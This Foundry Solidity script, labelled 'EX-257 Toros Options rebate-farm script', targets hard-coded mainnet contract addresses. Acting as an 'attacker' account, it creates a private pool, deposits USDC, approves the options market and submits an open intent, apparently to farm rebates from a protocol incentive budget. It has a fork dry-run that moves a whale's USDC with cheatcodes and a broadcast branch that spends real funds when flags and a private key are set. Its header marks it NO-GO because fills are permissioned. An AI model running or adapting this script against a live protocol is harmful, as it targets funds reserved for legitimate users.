// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Script} from "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IChamberFactory {
    struct Asset { address asset; bool isDeposit; }
    function createFund(
        bool _privatePool,
        address _manager,
        string calldata _managerName,
        string calldata _fundName,
        string calldata _fundSymbol,
        uint256 _performanceFeeNumerator,
        uint256 _managerFeeNumerator,
        uint256 _entryFeeNumerator,
        uint256 _exitFeeNum,
        Asset[] calldata _supportedAssets
    ) external returns (address poolLogic);
    function isPool(address) external view returns (bool);
    function isPaused() external view returns (bool);
    function getExitCooldown() external view returns (uint256);
}
interface IPoolLogic {
    function deposit(address asset, uint256 amount) external returns (uint256);
    function execTransaction(address to, bytes calldata data) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}
interface IOpenIncentive {
    function bpsOf(address) external view returns (uint256);
    function vaultBps() external view returns (uint256);
    function dailyCap6() external view returns (uint256);
    function vaultFactory() external view returns (address);
    function usdc() external view returns (address);
}
struct InstrumentId { address optionAsset; uint96 subId; }
interface IMarket {
    function bsBand(InstrumentId calldata) external view returns (uint256 lo, uint256 hi);
    function instrumentKey(InstrumentId calldata) external pure returns (bytes32);
    function instruments(bytes32) external view returns (bool allowed, bool isCall, uint64 expiry, uint128 strike);
    function submitIntent(uint8 kind, InstrumentId calldata instrument, uint256 amount, uint256 limit) external returns (uint256);
}
interface IOracle {
    function getUpdatedAt(bytes32) external view returns (uint256);
    function hasPrice(bytes32) external view returns (bool);
}
interface IAssetHandler {
    function assetMaxPriceAge(address) external view returns (uint256);
}

/// @notice EX-257 Toros Options rebate-farm script. NO-GO as of 2026-12-30 because
///         executor fill is permissioned and cannot be manufactured.
///         Default is a fork dry-run. Broadcast requires EXPLICIT_BROADCAST=YES,
///         CONFIRM_EX_257=YES, PRIVATE_KEY, and a fresh oracle mark within 90s
///         of a 4-hourly Toros surface push. Never broadcasts a fill (only the
///         user's own pool creation, deposit, approve and open intent).
contract TorosRebateFarmScript is Script {
    address constant MARKET = 0xcC3f04C5AF8dFa03a829C5648d05AC3713A7c9b8;
    address constant INCENTIVE = 0x4cF72acaAfA954DCAB42d3d71FA1E5184CB1dc3F;
    address constant ORACLE = 0x8fFa842026874259b47603fcB2394Dccb530A25C;
    address constant FACTORY = 0x49Afe3abCf66CF09Fab86cb1139D8811C8afe56F;
    address constant ASSET_HANDLER = 0x559082da2Be5b23bF4339Fd610Cd4404Fe5f8013;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant AAVE_ATOKEN_WHALE = 0x4e65fE4DbA92790696d040ac24Aa414708F5c0AB;
    address constant OPT_ETH = 0x4BB4C3CDc7562f08e9910A0C7D8bB7e108861eB4;
    uint96 constant SUB_ETH = 39614082287924319838578023168; // live ETH call stub; dossier prose ...180 is a typo

    function run() external {
        string memory exp = vm.envOr("EXPLICIT_BROADCAST", string("NO"));
        string memory conf = vm.envOr("CONFIRM_EX_257", string("NO"));
        bool doBroadcast = keccak256(bytes(exp)) == keccak256(bytes("YES"))
            && keccak256(bytes(conf)) == keccak256(bytes("YES"));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address attacker = vm.envOr("ATTACKER_ADDRESS", address(0xBEEF));
        if (doBroadcast) {
            require(pk != 0, "ABORT: PRIVATE_KEY not set");
            attacker = vm.addr(pk);
        }
        console2.log("EX-257 mode:", doBroadcast ? "BROADCAST" : "DRY-RUN");
        console2.log("block timestamp:", block.timestamp);
        console2.log("attacker:", attacker);

        // Preflight on-chain state
        require(!IChamberFactory(FACTORY).isPaused(), "ABORT: Chamber factory paused");
        require(IChamberFactory(FACTORY).getExitCooldown() == 86400, "ABORT: cooldown unexpected");
        require(IOpenIncentive(INCENTIVE).vaultFactory() == FACTORY, "ABORT: vaultFactory changed");
        require(IOpenIncentive(INCENTIVE).usdc() == USDC, "ABORT: incentive USDC changed");
        uint256 vaultBps = IOpenIncentive(INCENTIVE).vaultBps();
        require(vaultBps > 0, "ABORT: vaultBps is zero");
        uint256 incBal = IERC20(USDC).balanceOf(INCENTIVE);
        require(incBal > 0, "ABORT: incentive budget empty");
        console2.log("vaultBps:", vaultBps);
        console2.log("OpenIncentive USDC budget:", incBal);

        InstrumentId memory inst = InstrumentId(OPT_ETH, SUB_ETH);
        bytes32 key = IMarket(MARKET).instrumentKey(inst);
        (bool allowed, bool isCall, uint64 expiry, uint128 strike) = IMarket(MARKET).instruments(key);
        require(allowed && expiry > block.timestamp, "ABORT: instrument not live");
        uint256 markUpdatedAt = IOracle(ORACLE).getUpdatedAt(key);
        uint256 maxAge = IAssetHandler(ASSET_HANDLER).assetMaxPriceAge(MARKET);
        console2.log("optionAsset ETH call, isCall:", isCall ? "true" : "false");
        console2.log("strike:", uint256(strike));
        console2.log("expiry:", uint256(expiry));
        console2.log("oracle updatedAt:", markUpdatedAt);
        console2.log("assetMaxPriceAge(MARKET):", maxAge);
        // Chamber guard TxGuard.isAddAssetCheckGuard reverts "no oracle mark" if stale.
        require(block.timestamp <= markUpdatedAt + maxAge, "ABORT: oracle mark stale > assetMaxPriceAge; Chamber guard reverts no oracle mark; wait for next 4-hourly surface push (~03:55 UTC) window");

        (uint256 lo, uint256 hi) = IMarket(MARKET).bsBand(inst);
        require(hi > lo, "ABORT: empty BS band");
        uint256 perUnit = hi / 2;
        uint256 amount = vm.envOr("OPTION_AMOUNT_D18", uint256(1e18));
        uint256 limit = amount * perUnit / 1e30;
        if (limit < 10e6) limit = 10e6;
        uint256 depositUsdc = vm.envOr("DEPOSIT_USDC", uint256(500e6));
        require(limit + 1e6 <= depositUsdc, "ABORT: limit exceeds deposit budget");

        if (!doBroadcast) {
            // Fork-only dry-run. Cheatcodes are never used in the broadcast branch.
            require(IERC20(USDC).balanceOf(AAVE_ATOKEN_WHALE) >= depositUsdc, "ABORT: fork USDC whale insufficient");
            vm.prank(AAVE_ATOKEN_WHALE);
            IERC20(USDC).transfer(attacker, depositUsdc);
            vm.startPrank(attacker);
            address pool = _createPool(attacker);
            IERC20(USDC).approve(pool, type(uint256).max);
            IPoolLogic(pool).deposit(USDC, depositUsdc);
            bool okApprove = IPoolLogic(pool).execTransaction(
                USDC, abi.encodeWithSelector(IERC20.approve.selector, MARKET, type(uint256).max)
            );
            require(okApprove, "ABORT: pool approve via execTransaction failed");
            _submitOpen(pool, inst, amount, limit);
            vm.stopPrank();
            console2.log("DRY-RUN pool:", pool);
            console2.log("DRY-RUN simulated open intent submitted (see IntentOpened event)");
            console2.log("NOTE: fill requires permissioned executor 0xadf50d7486ce33d7352e5af283b06807cf4caaa3 + order-signer signature; not permissionless. No tx was broadcast.");
            return;
        }

        // Broadcast branch: real funds, no deal/cheat pranks.
        require(IERC20(USDC).balanceOf(attacker) >= depositUsdc, "ABORT: insufficient USDC in sender");
        vm.startBroadcast(pk);
        address pool = _createPool(attacker);
        IERC20(USDC).approve(pool, type(uint256).max);
        IPoolLogic(pool).deposit(USDC, depositUsdc);
        bool okApprove = IPoolLogic(pool).execTransaction(
            USDC, abi.encodeWithSelector(IERC20.approve.selector, MARKET, type(uint256).max)
        );
        require(okApprove, "ABORT: pool approve failed");
        _submitOpen(pool, inst, amount, limit);
        vm.stopBroadcast();
        console2.log("BROADCAST pool:", pool);
        console2.log("BROADCAST open intent submitted (see IntentOpened event)");
        console2.log("Next: this intent expires/refunds after intentTtl=60s unless the permissioned Toros executor fills it.");
    }

    function _createPool(address manager) internal returns (address pool) {
        IChamberFactory.Asset[] memory assets = new IChamberFactory.Asset[](2);
        assets[0] = IChamberFactory.Asset(USDC, true);
        assets[1] = IChamberFactory.Asset(MARKET, false);
        pool = IChamberFactory(FACTORY).createFund(
            true, manager, "attacker", "Rebate Farm", "FARM", 0, 0, 0, 0, assets
        );
        require(IChamberFactory(FACTORY).isPool(pool), "ABORT: pool not registered");
    }

    function _submitOpen(address pool, InstrumentId memory inst, uint256 amount, uint256 limit) internal {
        bytes memory data = abi.encodeWithSignature(
            "submitIntent(uint8,(address,uint96),uint256,uint256)", uint8(0), inst, amount, limit
        );
        require(IPoolLogic(pool).execTransaction(MARKET, data), "ABORT: submitIntent via guard failed");
    }
}
